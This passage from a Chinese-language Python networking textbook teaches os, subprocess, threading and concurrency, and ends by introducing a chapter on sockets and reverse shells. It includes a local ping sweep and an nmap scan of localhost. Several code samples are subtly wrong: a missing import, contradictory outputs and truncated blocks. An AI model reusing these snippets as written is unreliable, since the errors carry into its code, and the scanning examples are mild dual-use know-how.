```python
>>> import os
>>> for file in os.walk("/directory"):
...     print(file)
```

此外，我们可以执行其他任务，例如检查某个字符串是文件还是目录。对于此任务，我们可以使用os.path.isfile()方法，如果参数是文件则返回True，如果是目录则返回False：

```python
>>> import os
>>> os.path.isfile("/directory")
False
>>> os.path.isfile("file.py")
True
```

如果需要检查文件是否存在于当前工作路径目录中，可以使用os.path.exists()方法，将要检查的文件或目录作为参数传递：

```python
>>> import os
>>> os.path.exists("file.py")
False
>>> os.path.exists("file_not_exists.py")
False
```

如果需要创建新的目录文件夹，可以使用os.makedirs('my_directory')方法。在下面的示例中，我们正在测试目录的存在性，并在文件系统中未找到该目录时创建一个新目录：

```python
>>> import os
>>> if not os.path.exists('my_directory'):
...     try:
...         os.makedirs('directory')
```

## 使用Python读取ZIP文件

你可能需要检索一个ZIP文件并提取其内容。在Python 3中，你可以使用`zipfile`模块将其读入内存。以下示例使用Python内置的`zipfile`库列出了ZIP文件中包含的所有文件名。

你可以在`zipfile`子文件夹的`read_zip_file.py`文件中找到以下代码：

```python
#!/usr/bin/env python3
import zipfile

def list_files_in_zip(filename):
    with zipfile.ZipFile(filename) as myzip:
        for zipinfo in myzip.infolist():
            yield zipinfo.filename

for filename in list_files_in_zip("files.zip"):
    print(filename)
```

上面的代码列出了ZIP归档文件中的所有文件，`list_files_in_zip(filename)`方法使用`yield`指令返回文件名。

> 关于zip模块的更多信息，你可以查阅官方文档：https://docs.python.org/3/library/zipfile.html。

使用这些方法的主要优势在于，它们提供了一种简便的方式，可以自动化操作系统中文件管理的过程。

既然你已经了解了如何处理文件，接下来让我们学习如何在Python中使用`subprocess`模块。

## 使用subprocess模块执行命令

`subprocess`模块使我们能够调用和与Python进程通信，向输入发送数据，并接收输出信息。使用此模块是执行和与操作系统命令通信或启动程序的首选方式。

此模块允许我们直接从Python运行和管理进程。这涉及处理标准输入（stdin）、标准输出（stdout）和返回码。

使用`subprocess`模块执行命令或调用进程的最简单方法是通过`run()`方法，该方法使用不同的参数运行一个进程，并返回已完成进程的实例。此实例将具有参数、返回码、标准输出（stdout）和标准错误（stderr）等属性：

```python
run(*popenargs, input=None, capture_output=False, timeout=None,
    check=False, **kwargs)
```

上述方法接收`popenargs`参数，该参数包含一个元组，其中包含要执行的命令及其参数。我们可以使用参数`stdout = subprocess.PIPE`在进程结束时获取标准输出，对标准错误也做同样处理，即`stderr = subprocess.PIPE`以获取标准错误。

如果`check`参数等于`True`，且退出码不为零，则会抛出`CalledProcessError`类型的异常。如果为`timeout`指定了以秒为单位的值，且进程执行时间超过指定时间，则会发生`TimeoutExpired`类型的异常。

有一个可选参数`input`，允许你向标准输入（stdin）传递字节或字符串。默认情况下，通信以字节进行；因此，任何输入都应该是字节，stdout和stderr也将是字节。如果通信以文本模式（字符串）进行，stdin、stdout和stderr也将是文本字符串。以下示例运行`ls -la`命令，该命令显示当前目录中的文件。

```python
>>> import subprocess
>>> process = subprocess.run(('ls','-la'),stdout = subprocess.PIPE)
>>> print(process.stdout.decode("utf-8"))
```

你可以使用`check = True`参数来处理异常，如以下示例所示，我们通过搜索一个不存在的文件夹来引发异常。

```python
>>> try:
>>>     process = subprocess.run(('find','/folder_not_exists','.'), stdout = subprocess.PIPE, check = True)
>>>     print(process.stdout.decode("utf-8"))
>>> except subprocess.CalledProcessError as error:
>>>     print('Error:', error)
```

有时，如果正在运行的程序返回错误的退出码，抛出异常是有用的。我们可以使用`check=True`参数在外部程序返回非零退出码时抛出异常。你可以在`subprocess`子文件夹的`subprocess_exception.py`文件中找到此代码：

```python
import subprocess
import sys

result = subprocess.run([sys.executable, "-c", "raise ValueError('error')"], check=True)
```

在执行输出中，我们可以看到相应的异常是如何被抛出的：

```
Traceback (most recent call last):
  File "<string>", line 1, in <module>
ValueError: error
Traceback (most recent call last):
  File "subprocess_exception.py", line 4, in <module>
    result = subprocess.run([sys.executable, "-c", "raise ValueError('error')"], check=True)
  File "/home/linux/anaconda3/lib/python3.8/subprocess.py", line 516, in run
    raise CalledProcessError(retcode, process.args,
subprocess.CalledProcessError: Command '['/home/linux/anaconda3/bin/python', '-c', "raise ValueError('error')"]' returned non-zero exit status 1.
```

如果我们使用`subprocess.run()`运行进程，父进程会一直挂起，直到子进程返回响应。一旦线程启动，我们的主进程就会阻塞，只有在线程终止后才会继续。`subprocess.run()`方法包含`timeout`参数，允许你在外部程序执行时间过长时停止它。你可以在`subprocess`子文件夹的`subprocess_timeout.py`文件中找到此代码：

```python
import subprocess
import sys

result = subprocess.run([sys.executable, "-c", "import time; time.sleep(10)"], timeout=5)
```

如果我们执行上面的代码，将会得到一个`subprocess.TimeoutExpired`异常。在上面的代码中，我们尝试运行的进程使用`time.sleep()`函数等待10秒。然而，我们传递了参数`timeout=5`，以便在5秒后终止线程。这解释了为什么我们调用`subprocess.run()`方法会生成`subprocess.TimeoutExpired`异常。

程序有时期望通过`stdin`参数传递输入。`input`参数允许你向线程的标准输入传递数据。你可以在`subprocess`子文件夹的`subprocess_input.py`文件中找到此代码：

```python
import subprocess
import sys

result = subprocess.run(
    [sys.executable, "-c", "import sys; print(sys.stdin.read())"],
    input=b"python"
)
```

在上面的代码中，如果你想通过将一个进程的输出作为另一个进程的输入来链接多个调用，`input`参数会很有用。

使用`subprocess`模块执行命令或调用进程的另一种方法是通过`call()`方法。例如，以下代码执行一个列出当前目录中文件的命令。你可以在`subprocess`子文件夹的`subprocess_call.py`文件中找到此代码：

```python
#!/usr/bin/python3
```

import os
from subprocess import call
print("当前路径", os.getcwd())
print("PATH 环境变量:", os.getenv("PATH"))
print("使用 subprocess 模块列出文件:")
call(["ls", "-la"])

在前面的代码中，我们使用 `subprocess` 模块来列出当前目录中的文件。

使用 `subprocess` 运行子进程很简单。我们可以使用 `Popen` 方法来启动一个运行特定命令的新进程。在下面的示例中，我们使用 `Popen` 方法来执行一个 `ping` 命令。你可以在 `subprocess` 子文件夹中的 `subprocess_ping_command.py` 文件中找到这段代码：

```python
import subprocess
import sys
print("操作系统:", sys.platform)
if sys.platform.startswith("linux"):
    command_ping = '/bin/ping'
elif sys.platform == "darwin":
    command_ping = '/sbin/ping'
elif os.name == "nt":
    command_ping = 'ping'
ping_parameter = '-c 1'
domain = "www.google.com"
p = subprocess.Popen([command_ping, ping_parameter, domain], shell=False,
                     stderr=subprocess.PIPE)
out = p.stderr.read(1)
sys.stdout.write(str(out.decode('utf-8')))
sys.stdout.flush()
```

在前面的代码中，我们使用 `subprocess` 模块来调用 `ping` 命令并获取该命令的输出，以评估特定域名是否响应 `ECHO_REPLY`。以下是执行前面脚本的示例：

```
PING www.google.com (142.250.184.4) 56(84) bytes of data.
64 bytes from mad41s10-in-f4.1e100.net (142.250.184.4): icmp_seq=1 ttl=118
time=9.57 ms
--- www.google.com ping statistics ---
1 packets transmitted, 1 received, 0% packet loss, time 0ms
rtt min/avg/max/mdev = 9.566/9.566/9.566/0.000 ms
```

`Popen` 函数的优势在于，与 `call` 函数相比，它提供了更大的灵活性，因为它将命令作为子程序在新进程中执行。下面的脚本与前面的非常相似。区别在于我们使用 `for` 循环来遍历一些网络机器。

你可以在 `subprocess` 子文件夹中的 `subprocess_ping_network.py` 文件中找到以下代码：

```python
#!/usr/bin/env python
from subprocess import Popen, PIPE
import sys
print("操作系统:", sys.platform)
if sys.platform.startswith("linux"):
    command_ping = '/bin/ping'
elif sys.platform == "darwin":
    command_ping = '/sbin/ping'
elif os.name == "nt":
    command_ping = 'ping'
for ip in range(1, 4):
    ipAddress = '192.168.18.' + str(ip)
    print("正在扫描 %s " % (ipAddress))
    subprocess = Popen([command_ping, '-c 1', ipAddress], stdin=PIPE,
                       stdout=PIPE, stderr=PIPE)
    stdout, stderr = subprocess.communicate(input=None)
    print(stdout)
    if b"bytes from " in stdout:
        print("IP 地址 %s 已响应 ECHO_REPLY！"
              % (stdout.split()[1]))
```

以下是执行前面脚本的示例：

```
正在扫描 192.168.18.1
b'PING 192.168.18.1 (192.168.18.1) 56(84) bytes of data.\n64 bytes from 192.168.18.1: icmp_seq=1 ttl=64 time=1.64 ms\n\n--- 192.168.18.1 ping statistics ---\n1 packets transmitted, 1 received, 0% packet loss, time 0ms\nrtt min/avg/max/mdev = 1.637/1.637/1.637/0.000 ms\n'
IP 地址 b'192.168.18.1' 已响应 ECHO_REPLY！
正在扫描 192.168.18.2
b'PING 192.168.18.2 (192.168.18.2) 56(84) bytes of data.\nFrom 192.168.18.21 icmp_seq=1 Destination Host Unreachable\n\n--- 192.168.18.2
ping statistics ---\n1 packets transmitted, 0 received, +1 errors, 100%
packet loss, time 0ms\n\n'
正在扫描 192.168.18.3
b'PING 192.168.18.3 (192.168.18.3) 56(84) bytes of data.\nFrom
192.168.18.21 icmp_seq=1 Destination Host Unreachable\n\n--- 192.168.18.3
ping statistics ---\n1 packets transmitted, 0 received, +1 errors, 100%
packet loss, time 0ms\n\n'
```

执行前面的脚本将向 192.168.18 网络范围内的三个 IP 地址发送 ICMP 请求。

以下脚本在 IP 地址为 127.0.0.1 的本地主机上执行 `nmap` 命令。你可以在 `subprocess` 子文件夹中的 `subprocess_nmap.py` 文件中找到以下代码：

```python
from subprocess import Popen, PIPE
process = Popen(['nmap', '127.0.0.1'], stdout=PIPE, stderr=PIPE)
stdout, stderr = process.communicate()
print(stdout.decode())
```

执行前面的脚本时，我们可以看到 `nmap` 进程的输出。输出将因你检查的主机而异。

```
$ python subprocess_nmap.py
Nmap scan report for localhost (127.0.0.1)
Host is up (0.00014s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
631/tcp  open  ipp
6789/tcp open  ibm-db2-admin
Nmap done: 1 IP address (1 host up) scanned in 0.08 seconds
```

以下脚本将检查我们的操作系统中是否安装了特定程序。你可以在 `subprocess` 子文件夹中的 `subprocess_program_checker.py` 文件中找到以下代码：

```python
import subprocess
program = input('请输入操作系统中的一个进程:')
process = subprocess.run(['which', program], capture_output=True,
                         text=True)
if process.returncode == 0:
    print(f'进程 "{program}" 已安装')
    print(f'二进制文件的位置是: {process.stdout}')
else:
    print(f'抱歉，{program} 未安装')
    print(process.stderr)
```

执行前面的脚本时，如果程序已安装在操作系统中，它会显示其安装路径。如果找不到该程序，它会返回一个错误。如果执行期间使用的操作系统是基于 Linux 的，它还会返回有关它尝试用于搜索命令的路径信息。

```
$ python subprocess_program_checker.py
请输入操作系统中的一个进程:python
进程 "python" 已安装
二进制文件的位置是: /home/linux/anaconda3/bin/python
$ python subprocess_program_checker.py
请输入操作系统中的一个进程:go
抱歉，go 未安装
which: no go in (/home/linux/anaconda3/bin:/home/linux/anaconda3/condabin:/home/linux/.poetry/bin:/home/linux/.local/bin:/usr/local/bin:/usr/bin:/var/lib/snapd/snap/bin:/usr/local/sbin:/usr/lib/jvm/default/bin:/opt/nessus/bin:/opt/nessus/sbin:/usr/bin/site_perl:/usr/bin/vendor_perl:/usr/bin/core_perl)
```

> 你可以在官方文档 https://docs.python.org/3/library/subprocess.html#popen-constructor 中获取更多关于 `Popen` 构造函数和 `Popen` 类提供的方法的信息。

使用 `subprocess.run()` 和 `subprocess.Popen()` 的区别在于，`subprocess` 模块的核心是 `subprocess.Popen()` 函数。`subprocess.run()` 方法是在 Python 3.5 中添加的，它是对 `subprocess.Popen` 的封装，旨在整合和统一其操作。它基本上允许你在线程上运行一个命令并等待其完成。

`run()` 方法会阻塞主进程，直到子进程中执行的命令完成，而使用 `subprocess.Popen`，你可以并行继续执行父进程任务，并在需要时调用 `subprocess.communicate` 来向线程传递或接收数据。

## 使用 subprocess 设置 virtualenv

你可以用 Python 做的一件事是流程自动化。例如，我们可以开发一个脚本，创建一个虚拟环境，并尝试在当前目录中查找名为 `requirements.txt` 的文件以安装所有依赖项。你可以在 `subprocess` 子文件夹中的 `subprocess_setup_venv.py` 文件中找到以下代码：

```python
import subprocess
from pathlib import Path
VENV_NAME = '.venv'
REQUIREMENTS = 'requirements.txt'
process = subprocess.run(['which', 'python3'], capture_output=True, text=True)
if process.returncode != 0:
    raise OSError('抱歉，python3 未安装')
python_process = process.stdout.strip()
print(f'在以下位置找到 Python: {python_process}')
```

在前面的代码中，我们检查系统中是否安装了 Python。如果安装了，它会返回其安装路径。我们继续执行一个创建虚拟环境的进程。

```python
process = subprocess.run('echo "$SHELL"', shell=True, capture_output=True, text=True)
shell_bin = process.stdout.split('/')[-1]
create_venv = subprocess.run([python_process, '-m', 'venv', VENV_NAME], check=True)
if create_venv.returncode == 0:
    print(f'你的虚拟环境 {VENV_NAME} 已创建')
else:
    print(f'你的虚拟环境 {VENV_NAME} 未创建')
```

在前面的代码中，我们使用 `subprocess` 模块，它允许我们执行 Python 进程来创建虚拟环境。

```python
pip_process = f'{VENV_NAME}/bin/pip3'
if Path(REQUIREMENTS).exists():
    print(f'找到需求文件 "{REQUIREMENTS}"')
    print('正在安装依赖项')
```

## 在Python中管理线程

1.  **线程**是一种编程技术，它允许应用程序在分配给进程的同一内存空间中同时执行多个操作。在处理过程中产生的每个执行流都称为一个线程，它可以执行一个或多个任务。
2.  线程允许我们的应用程序在同一进程空间中并发执行多个操作。在Python中，`threading`模块使得使用线程进行编程成为可能。在线程的可能状态中，我们可以重点介绍：
    -   **新建**，一个尚未启动且未分配任何资源的线程。
    -   **可运行**，线程正在等待运行。
    -   **运行中**，线程正在被执行。
    -   **未运行**，线程已被暂停，因为另一个线程获得了优先权，或者因为线程正在等待一个长时间运行的I/O操作完成。
    -   **已完成**，线程已完成其执行。

## 创建一个简单的线程

要在Python中使用线程，我们可以使用`threading`模块，它提供了一个更方便的接口，允许开发者处理多个线程。使用线程最简单的方法是实例化一个带有目标函数的`Thread`类对象，并调用其`start()`方法。

线程可以接收参数，这些参数随后会被目标函数使用。任何类型的对象都可以作为参数传递给线程。在下面的例子中，我们创建了四个线程，每个线程打印一条不同的消息，该消息作为参数传递给`thread_message(message)`方法。你可以在`threading`子文件夹中的`threading_init.py`文件中找到以下代码：

```python
import threading
def myTask():
    print("Hello World: {}".format(threading.current_thread()))
myFirstThread = threading.Thread(target=myTask)
myFirstThread.start()
```

如果我们调用`help(threading.Thread)`命令，可以看到更多关于启动线程的`start()`方法的信息：

```
start(self)
|           Start the thread's activity.
|           It must be called at most once per thread object. It arranges
for the
|           object's run() method to be invoked in a separate thread of
control.
|           This method will raise a RuntimeError if called more than
once on the
|           same thread object.
```

> 关于`threading`模块的文档可在 https://docs.python.org/3/library/threading.html 获取。

## 使用threading模块

**threading模块**包含一个`Thread`类，我们需要扩展它来创建我们自己的执行线程。`run`方法将包含我们希望在线程上执行的代码。

在Python中构建新线程之前，让我们回顾一下Python `Thread`类的`__init__()`方法构造函数，看看我们需要传递哪些参数：

```python
# Python Thread class Constructor
def __init__(self, group=None, target=None, name=None, args=(),
            kwargs=None, verbose=None):
```

**Thread类构造函数**接受五个参数：

-   group：一个为未来扩展保留的特殊参数
-   target：由`run()`方法调用的可调用对象
-   name：线程的名称
-   args：用于目标调用的参数元组
-   kwargs：用于调用基类构造函数的字典关键字参数

让我们创建一个简单的脚本，然后用它来创建我们的第一个线程。你可以在`threading`子文件夹中的`threading_logging.py`文件中找到以下代码：

```python
import threading
import logging
import time
logging.basicConfig(level=logging.DEBUG,format='[%(levelname)s] - %(threadName)-10s : %(message)s')
def thread(name):
    logging.debug('Starting Thread ' + name)
    time.sleep(5)
    print("%s: %s" % (name, time.ctime(time.time())))
    logging.debug('Stopping Thread ' + name)
def check_state(thread):
    if thread.is_alive():
        print(f'Thread {thread.name} is alive.')
    else:
        print(f'Thread {thread.name} it not alive.')
```

在前面的代码中，我们声明了两个函数`thread(name)`和`check_state(thread)`，用于执行和检查每个创建的线程的状态。此外，我们使用`logging`模块来调试和监控与线程相关的行为。

```python
th1 = threading.Thread(target=thread, args=('MyThread',))
th2 = threading.Thread(target=thread, args=('MyThread2',))
th1.setDaemon(True)
th1.start()
th2.start()
check_state(th1)
check_state(th2)
while(th1.is_alive()):
    logging.debug('Thread is executing...')
    time.sleep(1)
th1.join()
th2.join()
```

在我们的主程序中，我们声明了两个线程，并调用`Thread`类的`start()`方法来执行在`myTask()`方法中定义的代码，而`join()`方法允许我们同步主进程和新线程。

此外，我们可以使用`is_alive()`方法来确定线程是否仍在运行或已经完成。此外，它还为我们提供了处理多个线程的能力，每个线程独立运行而不影响其他线程的行为。

定义我们自己的线程的另一种方法是定义一个继承自`threading.Thread`类的类。在这个类中，我们可以定义`__init__()`构造函数来初始化将在类中使用的参数和变量。在初始化类的所有变量和函数之后，我们定义`run()`方法，其中包含我们希望在调用`start()`方法时执行的代码。

现在，让我们创建我们的线程。在下面的例子中，我们创建了一个名为`MyThread`的类，它继承自`threading.Thread`。`run()`方法包含在每个线程内部执行的代码，因此我们可以使用`start()`方法来启动一个新线程。

你可以在`threading`子文件夹中的`threading_run.py`文件中找到以下代码：

```python
import threading
class MyThread(threading.Thread):
    def __init__(self, message):
        threading.Thread.__init__(self)
        self.message = message
    def run(self):
        print(self.message)
def test():
    for num in range(0, 10):
        thread = MyThread("I am the "+str(num)+" thread")
        thread.name = num
        thread.start()
if __name__ == '__main__':
    import timeit
    print(timeit.timeit("test()", setup="from __main__ import test",number=5))
```

在前面的代码中，我们使用`Thread`类的`run()`方法来包含我们希望以并发方式为每个线程执行的代码。

此外，我们可以使用`thread.join()`方法来等待线程完成。`join`方法用于阻塞线程，直到线程完成其执行。你可以在`threading`子文件夹中的`threading_join.py`文件中找到以下代码：

```python
import threading
class thread_message(threading.Thread):
    def __init__(self, message):
        threading.Thread.__init__(self)
        self.message = message
    def run(self):
        print(self.message)
threads = []
def test():
    for num in range(0, 10):
        thread = thread_message("I am the "+str(num)+" thread")
        thread.start()
        threads.append(thread)
```

## Python中的多进程

在实现了fork系统调用的操作系统上，可以轻松创建多进程而非线程来处理并发。由于它使用子进程而非线程，因此可以在Unix和Windows系统上执行多个并发操作，而不受**全局解释器锁（GIL）**的限制。

使用进程与使用线程非常相似。区别在于你需要使用`multiprocessing`模块而不是`threading`模块。在这种情况下，应使用`Process()`方法，其工作方式与使用`threading`模块的`Thread()`方法类似。

在下面的示例中，我们使用`Process()`方法创建两个进程，每个进程都与一个线程相关联。你可以在`multiprocessing`子文件夹中的`multiprocessing_process.py`文件中找到以下代码：

```python
import multiprocessing
import logging
import time
logging.basicConfig(level=logging.DEBUG,format='[%(levelname)s] - %(threadName)-10s : %(message)s')
def thread(name):
    logging.debug('Starting Process '+ name)
    time.sleep(5)
    print("%s: %s" % (name, time.ctime(time.time())))
    logging.debug('Stopping Process '+ name)
def check_state(process):
    if process.is_alive():
        print(f'Process {process.name} is alive.')
    else:
        print(f'Process {process.name} is not alive.')
```

在我们的主程序中，我们创建了2个进程实例，并使用`check_state()`方法检查它们的状态，该方法内部调用`is_alive()`方法来确定进程是否正在运行。

```python
if __name__ == '__main__':
    process = multiprocessing.Process(target=thread, args=('MyProcess',))
    process2 = multiprocessing.Process(target=thread, args=('MyProcess2',))
    check_state(process)
    check_state(process2)
    process.start()
    process2.start()
    check_state(process)
    check_state(process2)
```

## Python中的多线程与并发

多线程应用程序背后的概念是，它允许我们在额外的线程上提供代码的副本并执行它们。这允许同时执行多个操作。此外，当一个进程被阻塞时，例如等待输入/输出操作，操作系统可以将计算时间分配给其他进程。

当我们提到多线程时，我们指的是一个可以同时执行多个线程的处理器。这些处理器通常有两个或更多线程在内核内积极竞争执行时间，当一个线程停止时，处理内核将开始运行另一个线程。

这些子进程之间的上下文切换非常快，给人一种计算机正在并行运行进程的印象，这赋予了我们多任务处理的能力。

## Python中的多线程

Python提供了一个API，允许开发者编写具有多个线程的应用程序。为了开始使用多线程，我们将在一个Python类内部创建一个新线程。这个类继承自`threading.Thread`，并包含管理一个线程的代码。

通过多线程，我们可以从一个主进程生成多个进程，并且可以使用每个线程以独立的方式执行不同的任务。你可以在`multithreading`子文件夹中的`ThreadWorker.py`文件中找到以下代码：

```python
import threading
class ThreadWorker(threading.Thread):
    def __init__(self):
        super(ThreadWorker, self).__init__()
    def run(self):
        for i in range(10):
            print(i)
```

现在我们有了`ThreadWorker`类，我们可以开始处理主类。你可以在`multithreading`子文件夹中的`main.py`文件中找到以下代码：

```python
import threading
from ThreadWorker import ThreadWorker
def main():
    thread = ThreadWorker()
    thread.start()
if __name__ == "__main__":
    main()
```

在前面的代码中，我们将`thread`变量初始化为`ThreadWorker`类的一个实例。然后我们调用线程的`start()`方法来调用`ThreadWorker`的`run()`方法。

## 使用ThreadPoolExecutor实现Python并发

运行多个线程就像同时运行多个不同的进程，但有一些额外的好处，其中我们可以强调：

- 进程的运行线程与主线程共享相同的数据空间，因此可以比在单独的进程中更容易地访问相同的信息或相互通信。
- 运行多线程进程通常比在单独的进程中运行等效进程需要更少的内存资源。
- 它允许简化需要并发执行多个操作的应用程序的设计。

对于Python中线程和进程的并发执行，我们可以使用`concurrent.futures`模块，该模块提供了一个高级接口，为我们提供了异步并行执行任务的能力。

该模块提供了`ThreadPoolExecutor`类，该类提供了一个异步执行任务的接口。这个类将允许我们回收现有的线程，以便我们可以将新任务分配给它们。我们可以使用`init`构造函数定义我们的`ThreadPoolExecutor`对象：

```python
>>> from concurrent.futures import ThreadPoolExecutor
>>> executor = ThreadPoolExecutor(max_workers=5)
```

在前面的指令中，我们使用构造函数方法创建一个`ThreadPoolExecutor`对象，使用最大工作线程数作为参数。在前面的示例中，我们将最大线程数设置为五，这意味着这个子进程组将只有五个线程同时运行。

为了使用我们的`ThreadPoolExecutor`，我们可以使用`submit()`方法，该方法接受一个函数作为参数，以异步方式执行该代码：

```python
>>> executor.submit(myFunction())
```

在下面的示例中，我们分析了这个类对象的创建。我们定义了一个`task()`函数，该函数允许我们使用`threading.get_ident()`方法显示当前线程标识符。你可以在`concurrent_futures`子文件夹中的`threadPoolConcurrency.py`文件中找到以下代码：

```python
from concurrent.futures import ThreadPoolExecutor
import threading
def task(n):
    print("Processing {}".format(n))
    print("Accessing thread : {}".format(threading.get_ident()))
    print("Thread Executed {}".format(threading.current_thread()))
def main():
    print("Starting ThreadPoolExecutor")
    executor = ThreadPoolExecutor(max_workers=3)
    future = executor.submit(task, (2))
    future = executor.submit(task, (3))
    future = executor.submit(task, (4))
    print("All tasks complete")
if __name__ == '__main__':
    main()
```

在前面的代码中，我们定义了主函数，其中`executor`对象被初始化为`ThreadPoolExecutor`类的一个实例，并且在这个对象上执行了一组新的线程。然后我们使用`threading.current_thread()`方法获取执行的线程。在前面脚本的以下输出中，我们可以看到三个具有这些标识符的不同线程已被创建。

```
$ python ThreadPoolConcurrency.py
Starting ThreadPoolExecutor
Processing 2
Accessing thread : 140508587771456
Thread Executed <Thread(ThreadPoolExecutor-0_0, started daemon 140508587771456)>
Processing 3
Accessing thread : 140508587771456
Thread Executed <Thread(ThreadPoolExecutor-0_0, started daemon 140508587771456)>
```

处理 4
访问线程：140508587771456
线程已执行 <Thread(ThreadPoolExecutor-0_0, started daemon 140508587771456)>
所有任务完成

> 关于 ThreadPoolExecutor 的更多信息，请参阅 https://docs.python.org/3/library/concurrent.futures.html#threadpoolexecutor。

## 使用上下文管理器执行 ThreadPoolExecutor

另一种实例化 ThreadPoolExecutor 的方法是使用 `with` 语句将其作为上下文管理器：

```
>>> with ThreadPoolExecutor(max_workers=2) as executor:
```

在下面的示例中，我们在主函数中将 ThreadPoolExecutor 作为上下文管理器使用，然后调用 `future = executor.submit(message, (message))` 来在线程池中处理每条消息。在下一个示例中，我们使用 5 个线程通过上下文管理器以异步方式执行任务。你可以在 `concurrent_futures` 子文件夹中的 `ThreadPoolExecutor.py` 文件中找到以下代码：

```
from concurrent.futures import ThreadPoolExecutor, as_completed
from random import randint
import threading
def execute(name):
    value = randint(0, 1000)
    thread_name = threading.current_thread().name
    print(f'I am {thread_name} and my value is {value}')
    return (thread_name, value)
with ThreadPoolExecutor(max_workers=5) as executor:
    futures = [executor.submit(execute,f'T{name}') for name in range(5)]
    for future in as_completed(futures):
        name, value = future.result()
        print(f'Thread {name} returned {value}')
```

在前面的代码中，一旦创建了线程池，我们就可以通过 `submit()` 方法来调度和执行线程。该方法的工作原理如下：

- 该方法接收要并发执行的 `execute()` 任务作为参数。
- 如果有可用线程，则将任务分配给该线程。
- 一旦线程被分配了任务，`submit` 方法就负责执行它。

下面的示例与前一个类似，只是我们使用 `ProcessPoolExecutor` 而不是 `ThreadPoolExecutor`，并且在 `execute()` 函数中，我们使用 `sleep()` 方法来应用延迟时间。你可以在 `concurrent_futures` 子文件夹中的 `processPool_concurrent_futures.py` 文件中找到以下代码：

```
from concurrent.futures import ProcessPoolExecutor
import os
def task():
    print("Executing our Task on Process {}".format(os.getpid()))
def main():
    executor = ProcessPoolExecutor(max_workers=3)
    task1 = executor.submit(task)
    task2 = executor.submit(task)
if __name__ == '__main__':
    main()
```

在下面的示例中，我们使用 `ThreadPoolExecutor` 类来定义一个包含 10 个工作线程的线程池，每个线程负责处理我们在 `url_list` 中定义的一个 URL。你可以在 `concurrent_futures` 子文件夹中的 `ThreadPoolExecutor_urls.py` 文件中找到以下代码：

```
import requests
from concurrent.futures import ThreadPoolExecutor, as_completed
from time import time
url_list = ["http://www.python.org", "http://www.google.com","http://www.packtpub.com", "http://www.goooooogle.com"]
def request_url(url):
    html = requests.get(url, stream=True)
    return url + "-->" + str(html.status_code)
process_list = []
with ThreadPoolExecutor(max_workers=10) as executor:
    for url in url_list:
        process_list.append(executor.submit(request_url, url))
    for task in as_completed(process_list):
        print(task.result())
```

在前面的代码中，我们使用 `executor.submit()` 方法向进程列表中添加新任务。在最后几行中，我们遍历进程并打印结果。执行时，我们可以看到对于每个 URL，它在使用 `requests` 模块发出请求后返回状态码，该模块需要安装在你的操作系统或虚拟环境中。

```
$ python ThreadPoolExecutor_urls.py
http://www.gooooooogle.com-->406
http://www.google.com-->200
http://www.python.org-->200
http://www.packtpub.com-->200
```

在这些模块提供的主要优势中，我们可以强调它们通过允许从另一个上下文访问状态来促进共享内存的使用，并且当我们的应用程序需要同时执行多个 I/O 操作时，它们是最佳选择。

## 总结

在本章中，我们学习了 Python 编程的主要系统模块，包括用于与操作系统交互的 `os` 和用于执行命令的 `subprocess`。我们还回顾了如何处理文件系统、管理线程以及并发。

通过练习本章提供的示例，你现在拥有足够的知识来自动化与操作系统、文件系统访问以及任务并发执行相关的任务。

在下一章中，我们将探索用于解析 IP 地址和域名的 `socket` 包，并使用 TCP 和 UDP 协议实现客户端和服务器。

## 问题

在结束之际，这里有一系列问题供你测试对本章内容的掌握程度。你可以在 *附录* 的 *评估* 部分找到答案：

1. 允许我们与文件系统交互的主要模块是什么？
2. 使用 `subprocess.run()` 和 `Popen()` 有什么区别？在什么情况下应该使用哪一个？
3. `concurrent.futures` 模块中的哪个类提供了异步执行任务并允许我们回收现有线程以便分配新任务的接口？
4. `threading` 模块中的哪个方法允许我们确定线程是否仍在运行或已经完成？
5. `threading` 模块中的哪个方法允许我们获取当前线程标识符？

## 延伸阅读

在以下链接中，你可以找到关于我们讨论的工具的更多信息，以及我们分析的一些模块的官方 Python 文档链接：

- **操作系统**模块文档：https://docs.python.org/3/library/os.html
- **子进程**模块文档：https://docs.python.org/3/library/subprocess.html
- **线程**模块文档：https://docs.python.org/3/library/threading.html
- **并发.futures**模块文档：https://docs.python.org/3/library/concurrent.futures.html

## 加入我们的 Discord 社区

加入我们社区的 Discord 空间，与作者和其他读者进行讨论：

https://packt.link/SecNet

![](img/94718076aff7986b25e38f5571b77c9e_100_0.png)

# 第 2 部分

## 使用 Python 进行网络脚本编写和数据包嗅探

在本部分中，你将学习如何使用 Python 库进行网络脚本编写，以及使用 `scapy` 模块开发用于分析网络数据包的脚本。

本书的这一部分包含以下章节：

- 第 3 章，套接字编程
- 第 4 章，HTTP 编程和 Web 认证
- 第 5 章，分析网络流量和数据包嗅探

# 3
## 套接字编程

本章将展示使用 Python 的 `socket` 模块进行网络基础编程。`socket` 模块提供了编写 TCP 和 UDP 客户端与服务器所需的所有必要组件，用于编写底层网络应用程序。我们还将介绍如何使用 `socket` 模块实现反向 shell，以及如何使用 TLS 实现安全套接字。

套接字编程是指一种抽象原则，两个程序可以通过使用互联网 TCP/IP 协议栈中不同协议的**应用程序编程接口 (API)** 来共享任何数据流，该协议栈通常由所有操作系统支持。我们还将介绍如何实现 HTTP 服务器以及用于解析 IP 域名和地址的套接字方法。

本章将涵盖以下主题：

- 了解用于网络请求的 `socket` 包
- 使用套接字实现反向 shell
- 使用 `socket` 模块实现简单的 TCP 客户端和 TCP 服务器
- 实现简单的 UDP 客户端和 UDP 服务器
- 在 Python 中实现 HTTP 服务器
- 使用 TLS 实现安全套接字

## 技术要求

为了充分利用本章内容，你需要具备操作系统中命令执行的一些基础知识。此外，你需要在本地机器上安装 Python 发行版。我们将使用 Python 3.10 版本，可从 https://www.python.org/downloads 获取。

本章的示例和源代码可在 GitHub 仓库中获取，地址为 https://github.com/PacktPublishing/Python-for-Security-and-Networking。

请查看以下视频以了解代码的实际运行效果：https://packt.link/Chapter03

## 理解用于网络请求的 socket 包

**套接字**是允许我们利用操作系统能力与网络交互的主要组件。你可以将套接字视为客户端和服务器之间的点对点通信通道。

网络套接字是在同一台机器或不同机器上的进程之间建立通信的一种简单方式。套接字的概念与 UNIX 操作系统中文件描述符的使用非常相似。用于处理文件的 `read()` 和 `write()` 等命令与处理套接字的行为类似。网络的套接字地址由 IP 地址和端口号组成。套接字的目的是通过网络进行进程间通信。

## Python 中的网络套接字

